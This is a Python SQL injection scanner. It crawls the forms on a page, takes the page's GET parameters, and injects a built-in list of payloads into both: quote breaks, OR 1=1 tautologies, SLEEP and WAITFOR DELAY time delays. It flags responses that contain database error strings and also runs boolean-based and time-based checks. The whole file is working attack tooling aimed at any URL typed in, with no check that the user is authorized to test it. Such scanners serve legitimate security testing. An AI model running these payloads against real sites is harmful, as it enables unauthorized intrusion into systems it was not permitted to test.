import requests
from bs4 import BeautifulSoup
from urllib.parse import urljoin, urlparse, parse_qs
import time

# -----------------------------
# CONFIGURATION
# -----------------------------

# Common SQL injection payloads
SQL_PAYLOADS = [
    "'", "\"", "'--", "\"--",
    "' OR '1'='1", "\" OR \"1\"=\"1",
    "' OR 1=1--",
    "' AND 1=2--",
    "' OR SLEEP(5)--",
    "'; WAITFOR DELAY '0:0:5'--"
]

# SQL error patterns to detect
SQL_ERRORS = [
    "sql syntax", "mysql_fetch", "ORA-01756",
    "SQLite error", "syntax error",
    "Warning: mysql", "Unclosed quotation mark"
]

# -----------------------------
# UTILITY FUNCTIONS
# -----------------------------

def get_all_forms(url):
    """Extract all forms from a webpage"""
    soup = BeautifulSoup(requests.get(url).text, "html.parser")
    return soup.find_all("form")


def get_form_details(form):
    """Extract form details (action, method, inputs)"""
    details = {}
    action = form.attrs.get("action", "")
    method = form.attrs.get("method", "get").lower()

    inputs = []
    for input_tag in form.find_all("input"):
        name = input_tag.attrs.get("name")
        input_type = input_tag.attrs.get("type", "text")
        inputs.append({"name": name, "type": input_type})

    details["action"] = action
    details["method"] = method
    details["inputs"] = inputs
    return details


def is_vulnerable(response):
    """Check if response contains SQL error"""
    for error in SQL_ERRORS:
        if error.lower() in response.text.lower():
            return True
    return False


# -----------------------------
# SCANNING FUNCTIONS
# -----------------------------

def scan_url(url, cookies=None):
    """Scan GET parameters"""
    parsed = urlparse(url)
    params = parse_qs(parsed.query)

    for param in params:
        for payload in SQL_PAYLOADS:
            test_params = params.copy()
            test_params[param] = payload

            try:
                res = requests.get(url, params=test_params, cookies=cookies)
                if is_vulnerable(res):
                    print(f"[+] Vulnerable GET parameter: {param}")
                    print(f"[+] Payload: {payload}")
                    return
            except Exception as e:
                pass


def scan_forms(url, cookies=None):
    """Scan all forms on a page"""
    forms = get_all_forms(url)
    print(f"[*] Found {len(forms)} forms on {url}")

    for form in forms:
        details = get_form_details(form)
        target_url = urljoin(url, details["action"])

        for payload in SQL_PAYLOADS:
            data = {}

            for input_field in details["inputs"]:
                if input_field["type"] == "text":
                    data[input_field["name"]] = payload
                else:
                    data[input_field["name"]] = "test"

            try:
                if details["method"] == "post":
                    res = requests.post(target_url, data=data, cookies=cookies)
                else:
                    res = requests.get(target_url, params=data, cookies=cookies)

                if is_vulnerable(res):
                    print("\n[!!!] SQL Injection Found!")
                    print(f"URL: {target_url}")
                    print(f"Payload: {payload}")
                    print(f"Form Inputs: {data}")
                    return

            except Exception:
                pass


def boolean_based_test(url, param, cookies=None):
    """Boolean-based SQLi detection"""
    true_payload = "1' OR '1'='1"
    false_payload = "1' AND '1'='2"

    try:
        res_true = requests.get(url, params={param: true_payload}, cookies=cookies)
        res_false = requests.get(url, params={param: false_payload}, cookies=cookies)

        if res_true.text != res_false.text:
            print(f"[+] Boolean-based SQLi detected in parameter: {param}")
    except:
        pass


def time_based_test(url, param, cookies=None):
    """Time-based SQLi detection"""
    payload = "1' OR SLEEP(5)--"

    start = time.time()
    try:
        requests.get(url, params={param: payload}, cookies=cookies)
        end = time.time()

        if end - start > 4:
            print(f"[+] Time-based SQLi detected in parameter: {param}")
    except:
        pass


# -----------------------------
# MAIN FUNCTION
# -----------------------------

def main():
    url = input("Enter URL: ").strip()
    cookie_input = input("Enter cookies (optional, format: key=value; key2=value2): ")

    cookies = {}
    if cookie_input:
        for pair in cookie_input.split(";"):
            key, value = pair.strip().split("=")
            cookies[key] = value

    print("\n[+] Starting SQL Injection Scan...\n")

    scan_url(url, cookies)
    scan_forms(url, cookies)

    # Additional tests
    parsed = urlparse(url)
    params = parse_qs(parsed.query)

    for param in params:
        boolean_based_test(url, param, cookies)
        time_based_test(url, param, cookies)

    print("\n[+] Scan Completed!")


if __name__ == "__main__":
    main()